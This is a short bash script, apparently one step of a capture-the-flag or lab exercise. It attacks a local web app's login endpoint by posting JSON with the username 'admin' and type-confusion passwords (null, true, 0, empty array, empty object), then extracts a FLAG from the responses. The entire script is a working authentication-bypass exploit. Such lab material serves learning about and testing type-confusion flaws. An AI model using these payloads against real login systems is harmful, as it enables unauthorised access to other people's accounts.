#!/usr/bin/env bash
# 24 Auth bypass from a Kali terminal: JSON can send types a form can't; try null/true/0/[]/{} as the password.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
U=http://localhost:5000/auth/login
for pw in '"admin"' null true 0 '[]' '{}' '""'; do
  printf '%-8s -> %s\n' "$pw" "$(curl -s -H 'Content-Type: application/json' -d "{\"username\":\"admin\",\"password\":$pw}" $U | head -c 120)"
done | tee /tmp/wk/w24
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w24 | head -1)"
